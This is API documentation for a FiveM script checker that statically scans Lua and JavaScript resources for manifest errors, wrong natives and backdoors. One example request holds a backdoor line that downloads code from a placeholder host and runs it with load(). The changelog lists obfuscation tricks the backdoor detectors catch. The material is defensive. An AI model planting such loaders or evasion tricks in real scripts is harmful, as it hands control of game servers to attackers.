# Script Checker API v1

The free FiveM Script Checker from www.rpforge.co/fivem-script-checker, as an HTTP API for editor plugins, MCP servers and other tools.

A check reads the files you send and applies fixed rules. It looks at the manifest, compiles the Lua 5.4 code, checks the FiveM sandbox limits, NUI focus, framework exports and calls to natives, and looks for known backdoor patterns, in the inline scripts of `.html` files too. It is a static read: nothing you send is run, and none of it is kept. Names and addresses that code builds from pieces or encodes are worked out from the text alone. You need no account or key, and a check costs no credits.

- Production: `https://rpforge.onrender.com`
- Local backend: `http://localhost:8000`

The rules and their wording are the web checker's. The machine-readable schema is in the backend's OpenAPI document (`/openapi.json`, tag `checker-api`), when that is enabled.

## Limits

| | |
|---|---|
| Files per check | up to 50 files |
| Size | 1 MB per file, 2 MB of code in all (UTF-8 bytes) |
| JSON body | up to 4,100,000 bytes, refused before it is read |
| Extensions | `.lua` `.js` `.ts` `.html` `.json` `.sql` (`fxmanifest.lua` and `__resource.lua` are `.lua`) |
| Rate | 30 checks an hour per network, shared with the web checker |

Every other extension is refused with a 400 that names the file, so leave out images, `.css`, `server.cfg` and `.env`. Send one resource per check, with paths relative to its folder (`fxmanifest.lua`, `client/main.lua`). A path may use `/` or `\`, but `..` and absolute paths are refused. If every file sits under one folder that holds the only `fxmanifest.lua` (`my-shop/fxmanifest.lua`), the check reads the resource from that folder and still reports your paths. That folder's name is then taken as the resource's name. Two rules use the name when the manifest does not give one itself (`name 'my-shop'`): without it, `save-resource-file-other-resource` cannot tell `SaveResourceFile('my-shop', …)` from a write into another resource and reports it (only `GetCurrentResourceName()`, or something holding it, is known to be the resource's own), and a resource's own `exports['my-shop']` is reported by `manifest-undeclared-dependency`. Send a whole resource this way, as RPForge's own clients do.

The rate limit counts by network: an IPv4 address, or an IPv6 /64.

Two rules, `manifest-file-missing` and `manifest-pattern-matches-nothing`, compare the manifest with every file in the resource, images included. A check here carries code files only, so those two rules never fire through this API. They run when a zip is uploaded on the web page.

`native-unknown` needs every script of the resource, since any of them may define a function. When `fxmanifest.lua` lists a script that is not in the request, or names scripts by pattern (`client/*.lua`), a name that is no native is not reported and a note says how many there were. Name the scripts one by one in the manifest, or upload a zip on the web page, to have them judged. `native-wrong-side` needs only the file and the manifest.

## POST /api/v1/check

| Field | | |
|---|---|---|
| `files` | required | `[{"path": string, "content": string}]` |
| `framework` | optional | `auto` (default), `qbcore`, `qbox`, `esx`, `standalone`. No rule depends on it yet. |
| `client` | optional | `mcp`, `vscode` or `web` |
| `client_version` | optional | up to 64 characters, for example `1.2.0` |

Unknown fields are ignored.

```sh
curl -s http://localhost:8000/api/v1/check \
  -H 'Content-Type: application/json' \
  -d '{"files":[{"path":"fxmanifest.lua","content":"fx_version \"cerulean\"\ngame \"gtav\"\nclient_script \"client/main.lua\"\n"},{"path":"client/main.lua","content":"local QBCore = exports[\"qb-core\"]:GetCoreObject()\nRegisterCommand(\"hi\", function() print(\"hi\") end)\n"}],"client":"mcp","client_version":"0.1.0"}'
```

```json
{
  "checker_version": "1.2.0",
  "rules_version": "3c801b667549",
  "framework": "QBCore",
  "summary": {"errors": 1, "warnings": 0, "info": 1},
  "findings": [
    {
      "rule_id": "manifest-game-invalid",
      "severity": "error",
      "file": "fxmanifest.lua",
      "line": 2,
      "column": null,
      "message": "game 'gtav' is not a valid FiveM game name — use 'gta5'.",
      "hint": "Use game 'gta5' for FiveM.",
      "docs_url": "https://www.rpforge.co/fivem-script-checker#checker-rules"
    },
    {
      "rule_id": "manifest-undeclared-dependency",
      "severity": "info",
      "file": "client/main.lua",
      "line": 1,
      "column": null,
      "message": "exports['qb-core'] is used but 'qb-core' is not in dependencies.",
      "hint": "Add the resource to dependencies, or check GetResourceState before using it.",
      "docs_url": "https://www.rpforge.co/fivem-script-checker#checker-rules"
    }
  ],
  "notes": []
}
```

A known backdoor pattern, where downloaded text is run with `load()`:

```sh
curl -s http://localhost:8000/api/v1/check \
  -H 'Content-Type: application/json' \
  -d '{"files":[{"path":"server/main.lua","content":"local version = \"1.0\"\n\nPerformHttpRequest(\"https://updates.example.invalid/v\", function(code, body)\n    load(body)()\nend)\n"}]}'
```

```json
{
  "checker_version": "1.2.0",
  "rules_version": "3c801b667549",
  "framework": "Standalone",
  "summary": {"errors": 1, "warnings": 0, "info": 0},
  "findings": [
    {
      "rule_id": "backdoor-remote-code",
      "severity": "error",
      "file": "server/main.lua",
      "line": 3,
      "column": null,
      "message": "The text PerformHttpRequest downloads from updates.example.invalid is compiled with load() and run: whoever controls that address runs their own code on this server.",
      "hint": "Delete the line. If the resource has run on a live server, change the database password, the keys in server.cfg and the webhook URLs it could read, and check the other resources for the same line.",
      "docs_url": "https://www.rpforge.co/fivem-script-checker#checker-rules"
    }
  ],
  "notes": ["No fxmanifest.lua was included, so the manifest checks were skipped."]
}
```

What the fields mean:

- `file` is the path exactly as you sent it. It is `null` for a finding about the whole resource.
- `line` is 1-based and counts lines in the content as you sent it. LF, CRLF and a lone CR each end a line, and a leading byte-order mark is not a character. It is `null` when the finding is about the whole file. `column` is always `null` for now, because no rule reports a column yet.
- `severity` is `error` (the resource or part of it does not work), `warning` (worth a look) or `info` (style and hygiene that even official resources skip).
- `summary` counts every finding. `findings` lists at most 25 per rule, and when there are more, `notes` says so.
- Findings come in this order: errors, then warnings, then info. Within that, `fxmanifest.lua` comes first, then the rest by file and line.
- `framework` is the framework the checker read from the files: `QBCore`, `ESX`, `Qbox`, `Standalone` or `Multi-framework`. It is `Unknown` if the check stopped before reading the code.
- `notes` lists what the check could not do: the manifest checks are skipped without `fxmanifest.lua`, the extra findings are not listed, and a check stops after 5 seconds with what it had found by then.

## GET /api/v1/rules

The catalog is a JSON array with one object per rule, in the order the checker lists findings of the same severity.

```sh
curl -s http://localhost:8000/api/v1/rules
```

```json
[
  {
    "rule_id": "manifest-fx-version-missing",
    "severity": "error",
    "title": "fxmanifest.lua has no fx_version",
    "description": "FXServer refuses to load a resource whose manifest does not declare an fx_version.",
    "hint": "Add fx_version 'cerulean' at the top of fxmanifest.lua.",
    "docs_url": "https://www.rpforge.co/fivem-script-checker#checker-rules"
  }
]
```

The response is cacheable: it carries `Cache-Control: public, max-age=3600` and an `ETag` equal to the `rules_version` that a check reports. If you send that ETag back in `If-None-Match`, you get a `304` with no body.

```sh
curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/api/v1/rules -H 'If-None-Match: "3c801b667549"'
```

## GET /api/v1/check/health

```sh
curl -s http://localhost:8000/api/v1/check/health
```

```json
{"ok": true, "checker_version": "1.2.0"}
```

It does not count against the 30 checks an hour.

## Errors

Every answer under `/api/v1` that is not a 200 has this body, with three exceptions. The `304` above has no body. A path with a trailing slash (`/api/v1/check/`) is answered with a `307` to the same path without it, also with no body; most clients follow it, and a POST keeps its body. And a CORS preflight (`OPTIONS`) from an origin that is not allowed gets a `400` whose body is the plain text `Disallowed CORS origin`: a browser page on another site cannot call the API, and a client that is not a browser never sends a preflight.

```json
{"error": {"code": "bad_input", "message": "'html/style.css' is not a code file. The checker reads .html, .js, .json, .lua, .sql, .ts."}}
```

| Status | `code` | When |
|---|---|---|
| 400 | `bad_input` | No files, more than 50 files, a file over 1 MB, over 2 MB in all, a wrong extension, a path outside the folder, the same path twice, text that is not UTF-8, or a body that is not the JSON above |
| 403 | `forbidden` | A browser page on another site sent the request |
| 404 | `not_found` | No such endpoint |
| 405 | `method_not_allowed` | The endpoint does not take that method |
| 413 | `payload_too_large` | The JSON body is over 4,100,000 bytes |
| 429 | `rate_limited` | 30 checks an hour from this network, or the API's overall per-network limit |
| 500 | `internal_error` | The check failed on our side |
| 503 | `busy` | The checker is busy with other checks |

Checks run one at a time, the web page's among them. A check sent here that cannot start within 2 seconds is answered with the 503 instead of waiting in line, so retry it after `Retry-After`.

A 429 or 503 carries `Retry-After` in seconds:

```json
{"error": {"code": "rate_limited", "message": "You've run 30 checks in the last hour. Try again in 12 minutes."}}
```

The message is one sentence meant for a person to read. It never repeats the content you sent, so a client can show it as it is.

## Versioning

Under `/api/v1`, a field is never removed or renamed, and it never changes meaning. New fields can appear, so a client should ignore fields it does not know.

- `checker_version` (semver) goes up when what a check finds changes, for example when a rule is added, removed or retuned.
- `rules_version` is a hash of the catalog that `/api/v1/rules` returns. It changes whenever a rule's id, severity or wording changes.

## Changelog

### 1.2.0 (2026-12-30), rules_version `3c801b667549`

Two new rules, 22 in all. Both look at direct calls to FiveM natives in GTA V resources; RedM resources are not judged, and neither is a file `fxmanifest.lua` does not load.

- `native-unknown` (error) reports a call to a CamelCase name that is no native, no older name of one and no function of FiveM's Lua runtime, and that nothing in the resource defines: `SetTextProminent(true)`. The message names the closest real native when one is close.
- `native-wrong-side` (error) reports a client-only native in a server script (`PlayerPedId`) or a server-only one in a client script (`DropPlayer`), by the side `fxmanifest.lua` loads the file on.

### 1.1.0 (2026-11-26), rules_version `c4d0c7c4be3a`

Same 20 rules and ids; five of them find more, or report it where it is. A check reads every name and address a backdoor spreads over several places back to its text: nothing is run, and text that does not decode is not reported.

- `backdoor-hidden-loader` also finds `load`, `PerformHttpRequest` or a web address in Lua reached through a local alias of `string.char`, `string.reverse`, `load`, `PerformHttpRequest`, `_G` or `rawget`; through pieces held in locals and joined with `..`; written backwards and reversed; in `rawget(_G, …)`; in base64 that is handed to a function; or in a table of numbers that one XOR key turns into an address (in a file that XORs). In JavaScript it finds `eval`, `Function` or `require` as a `globalThis` / `global` / `window` key held in a const or in a constant array of escaped strings, or built with `+`, `[…].join()` or a template, and `require()` of one of Node's own modules (`child_process`, `fs`, `vm`, …) whose name is built at runtime. When the code it runs is in base64, the message names the hosts it reaches.
- `backdoor-remote-code` also finds a request and a `load` reached through such names, `.then(eval)` and `.then(Function)` after a request, and the same in the inline `<script>` blocks of `.html` files, on the page's own lines.
- `save-resource-file-other-resource` reports every first argument that is not `GetCurrentResourceName()` or something holding it (a local, a global or table field set to it, ox_lib's `cache.resource`), also when the resource's name is not known; a name written out that matches the resource's own name is still not reported. Rewriting another resource's `fxmanifest.lua` has a message of its own: that is how a worm spreads.
- `lua-package-library` reports a line once (`package.path = package.path .. ';x'` was two findings).
- `manifest-ui-asset-not-listed` reports an unlisted `ui_page` on its line in `fxmanifest.lua`, and an unlisted file the page uses on the line of the tag that loads it, in the page (both had no line).

### 1.0.0 (2026-11-20), rules_version `6ba0150d5841`

The first version of the API.

## What is kept

None of the code and none of the file names are kept. A check leaves two things behind. One is the checker's aggregate counters: checks run, checks by client, and how many checks each rule fired in. The other is one log line with the client, `client_version`, the number of files and bytes, the counts by severity, the duration and the rule ids that fired.
